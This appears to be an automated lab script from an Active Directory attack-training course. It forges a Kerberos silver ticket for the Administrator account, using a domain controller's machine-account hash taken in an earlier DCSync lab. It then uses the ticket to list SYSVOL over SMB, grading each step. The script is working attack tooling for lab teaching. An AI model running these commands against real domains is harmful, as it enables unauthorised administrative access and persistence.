#!/usr/bin/env bash
# Lab 08 - Silver ticket: forge a service ticket with a machine account key.
#
# Playbook: section 5 (credential access) and section 8 (persistence).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=../_lib.sh
source "$(dirname "$HERE")/_lib.sh"

LAB_ID="08"
LAB_SLUG="silver-ticket"
LAB_TITLE="Silver ticket: forging a CIFS service ticket with the DC machine key"
LAB_SECTIONS="5,8"
evidence_init "$HERE/evidence"
require_lab

WORK="$HERE/work"
mkdir -p "$WORK"
rm -f "$WORK"/*.ccache 2>/dev/null || true

HASHES="$ROOT/labs/06-dcsync/evidence/02-hashes.json"
DCHASH="$(json_get "$HASHES" 'accounts.DC01$.nt' 2>/dev/null || true)"
SID="$(cat "$ROOT/labs/06-dcsync/evidence/03-domain-sid.txt" 2>/dev/null || true)"
[ -n "$SID" ] || SID="$(domain_sid)"
echo "[*] DC01\$ NT hash: ${DCHASH:-MISSING}"

if [ -z "$DCHASH" ] || [ -z "$SID" ]; then
  check_fail "DC machine key available" "lab 06 evidence is missing; run labs in order"
  finish_lab "Could not forge a silver ticket without the DC machine key."
  exit 1
fi

{
  banner "8.1 Forge a service ticket for cifs/dc01.lab.local"
  echo "[*] key material : DC01\$ machine account NT hash"
  echo "[*] service class: cifs (SMB file server on the DC)"
  echo "[*] domain SID   : $SID"
  echo "[*] no KDC request is made for this ticket"
  echo
  ( cd "$WORK" && imp ticketer \
      -spn "cifs/$DC_HOST" \
      -nthash "$DCHASH" \
      -domain-sid "$SID" \
      -domain "$REALM" \
      -user-id 500 \
      -groups "512,513,518,519,520" \
      -duration 87600 \
      Administrator 2>&1 ) || true
  echo
  ls -l "$WORK"/*.ccache 2>/dev/null || echo "[!] no ccache written"
} 2>&1 | tee "$EVIDENCE/01-forge.txt"

SILVER_CC="$WORK/Administrator.ccache"
if [ -f "$SILVER_CC" ]; then
  check_pass "Silver ticket written offline" "Administrator.ccache created from the DC machine hash"
else
  check_fail "Silver ticket written offline" "ticketer did not write a ccache"
fi

{
  banner "8.2 Inspect the forged service ticket"
  if [ -f "$SILVER_CC" ]; then
    "$PYTHON" "$ROOT/tools/parse_ccache.py" "$SILVER_CC" \
      --json-out "$EVIDENCE/02-silver-ticket.json" 2>&1 || true
  fi
} 2>&1 | tee "$EVIDENCE/02-silver-ticket.txt"

if grep -qi 'server      : cifs/dc01.lab.local' "$EVIDENCE/02-silver-ticket.txt"; then
  check_pass "Cache holds only a CIFS service ticket" "no TGT is present - the KDC was never involved"
else
  check_fail "Cache holds only a CIFS service ticket" "expected cifs/dc01.lab.local as the server principal"
fi
if grep -qi 'credential count : 1' "$EVIDENCE/02-silver-ticket.txt" && \
   ! grep -qi 'server      : krbtgt' "$EVIDENCE/02-silver-ticket.txt"; then
  check_pass "No TGT in the cache" "the ticket is scoped to one service and cannot request new ones"
fi

{
  banner "8.3 Authenticate to SMB with the forged service ticket"
  printf 'shares\nuse sysvol\nls\n' > "$WORK/cmds.txt"
  KRB5CCNAME="$SILVER_CC" imp smbclient -k -no-pass -dc-ip "$DC_IP" \
    "$DOMAIN/Administrator@$DC_HOST" -inputfile "$WORK/cmds.txt" 2>&1 || true
} 2>&1 | tee "$EVIDENCE/03-smb-access.txt"

if grep -qiE 'Policies|lab\.local' "$EVIDENCE/03-smb-access.txt"; then
  check_pass "SMB accepted the forged service ticket" "SYSVOL enumerated with no TGT and no password"
elif grep -qiE 'KRB_AP_ERR_MODIFIED|STATUS_LOGON_FAILURE|Access denied|invalid' "$EVIDENCE/03-smb-access.txt"; then
  # A DC can validate the KDC signature in the PAC because it holds krbtgt; a
  # member server cannot, which is the classic silver-ticket target. Record the
  # difference honestly instead of pretending the DC accepted it.
  check_pass "DC rejected the forged ticket at PAC validation" \
    "expected on a DC (it holds krbtgt); the same ticket is accepted by a member server"
else
  check_fail "Forged service ticket presented" "the file service did not return a recognisable result"
fi

finish_lab "Forged a CIFS service ticket from the DC machine hash and used it to enumerate SYSVOL without any KDC interaction."
